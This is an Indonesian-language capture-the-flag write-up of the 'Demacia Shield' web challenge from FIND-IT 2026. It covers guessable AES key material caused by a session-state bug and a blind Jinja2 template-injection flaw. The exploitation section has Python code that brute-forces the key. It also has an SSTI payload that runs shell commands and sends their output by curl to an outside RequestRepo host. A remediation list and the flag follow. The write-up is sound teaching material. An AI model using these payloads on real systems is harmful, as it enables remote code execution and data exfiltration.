# Demacia Shield

| Field | Keterangan |
| :--- | :--- |
| **Event** | FIND-IT 2026 (Penyisihan) |
| **Kategori** | Web Exploitation |
| **Vulnerability** | AES-128 Key Lemah, State Desynchronization, Blind SSTI -> RCE (CWE-502, CWE-1321) |
| **Tools** | Python, requests, PyCryptodome, Burp Suite, RequestRepo |

## Ringkasan
Web memiliki proteksi berbasis kata sandi tersembunyi: semua request ke endpoint analisis dienkripsi dengan AES-128 yang kunci dan IV-nya diturunkan dari SHA-256 sebuah string rahasia. Karena bug desinkronisasi state di backend Python, string yang di-hash bukanlah kombinasi yang diharapkan melainkan `None:session_seed`. Dengan menebak material kunci tersebut, request dapat dienkripsi dan diterima, membuka akses ke endpoint analisis yang ternyata rentan terhadap **blind SSTI** dan berujung pada eksekusi perintah (RCE) untuk membaca flag.

## Reconnaissance & Analisis
Buka halaman utama dan baca deskripsi challenge:

![Deskripsi challenge](./assets/01.png)

Halaman berisi input yang tampaknya membuka jalan ke halaman administrator:

![Halaman utama](./assets/02.png)

Setiap kali memproses input, ada halaman matematika yang harus dijawab; jawaban yang terlambat akan membuat sesi menjadi *invalid*. Karena itu, dibuat script Python untuk menyelesaikan soal matematika otomatis dan menyelami alurnya lebih dalam:

![Alur app](./assets/03.png)

Validasi yang terlihat di frontend mencegah SSTI, misalnya karakter `{}`. Namun ini hanya berlaku di frontend, dan ada 2 decoy lain yang perlu diabaikan:

![Validasi frontend dan decoy](./assets/04.png)

Dari kode JavaScript terlihat sistem menggunakan **AES-128**: 4 word pertama (16 byte) dari hash SHA-256 dipakai sebagai key, dan 16 byte berikutnya sebagai IV. Analisis lebih lanjut menemukan bahwa backend Python mengalami bug *State Desync* sehingga yang di-hash justru `None:session_seed`, bukan kombinasi `answer:session_seed` yang diduga:

![Kode JS AES](./assets/05.png)

## Akar Kerentanan

1. **State desynchronization pada backend**: setelah verifikasi jawaban matematika, variabel `answer` hilang dari sesi (bernilai `None`). Karena konversi `None` menjadi string `"None"` di Python, backend tidak sadar memakai string `None:session_seed` sebagai material kunci enkripsi. Ini membuat kunci dapat ditebak dan diprediksi.
2. **Desain enkripsi yang lemah**: key dan IV diturunkan deterministik dari SHA-256 sebuah string yang dapat ditebak, bukan dari kunci rahasia yang kuat. Akibatnya seluruh "enkripsi" hanya berupa obfuscation.
3. **Blind SSTI pada endpoint analisis**: setelah proteksi terlewati, parameter yang diteruskan dirender sebagai template Jinja2 secara *blind* (output tidak langsung terlihat), sehingga diperlukan ekstraksi out-of-band (OOB) untuk membuktikan RCE.

## Eksploitasi

Langkar 1: menebak material kunci backend dengan brute-force kombinasi, lalu mengirim payload terenkripsi ke `/api/analyze`:

```python
candidates = [
    f"{sid}:{seed}",
    f"None:{seed}",
    f"{seed}:{sid}",
    ...
]
for mat in candidates:
    digest = hashlib.sha256(mat.encode('utf-8')).digest()
    key = digest[:16]
    iv = digest[16:32]
    cipher = AES.new(key, AES.MODE_CBC, iv)
    ct = cipher.encrypt(pad(pt.encode('utf-8'), AES.block_size))
    ...
```

Script berhasil menemukan material yang benar: backend menggunakan `None:session_seed`. Setelah itu, dibuat shell interaktif yang mengenkripsi setiap payload dengan kunci tersebut:

![Shell berhasil terbuka](./assets/06.png)

Payload SSTI seperti `{{7*7}}` dieksekusi secara *blind*. Blokir oleh filter `config`, jadi digunakan jalur alternatif:

```jinja
{{ request.application.__globals__.__builtins__.__import__('os').popen('curl -X POST -d "$(ls -la)" http://s1hwvugk.requestrepo.com').read() }}
```

Hasil dikirim ke RequestRepo (out-of-band), membuktikan RCE berhasil:

![RCE terkonfirmasi via OOB](./assets/07.png)

Setelah itu tinggal mencari lokasi flag. Tidak ada di root, jadi langsung grep kata `findit` pada `app.py` untuk menemukan isi flag.

## Remediasi

- **Perbaiki state sesi**: pastikan semua data yang diperlukan tetap tersimpan sepanjang siklus request (misalnya simpan `answer` di memori atau verifikasi ulang di langkah eksekusi), jangan bersandar pada variabel global yang bisa menjadi `None`.
- **Gunakan kriptografi yang benar**: jangan membangun enkripsi custom dari hash yang dapat ditebak. Gunakan mekanisme sesi standar framework dengan secret acak, dan perlakukan endpoint internal sebagai sangrai kepercayaan (trust boundary), bukan tepercaya karena "terenkripsi".
- **Sanitasi template secara ketat**: jangan pernah merender input pengguna sebagai template. Aktifkan proteksi SSTI bawaan, gunakan allowlist template, dan larang akses ke objek esoterik seperti `__globals__`/`__builtins__`.
- **Batasi akses keluar**: endpoint analisis seharusnya tidak boleh melakukan request keluar ke internet; batasi akses jaringan server (egress firewall) agar eksfiltrasi OOB sulit dilakukan.

## Flag

```text
FindITCTF{d3m4c14_sh13ld_bl1nd_sst1_pwn3d}
```
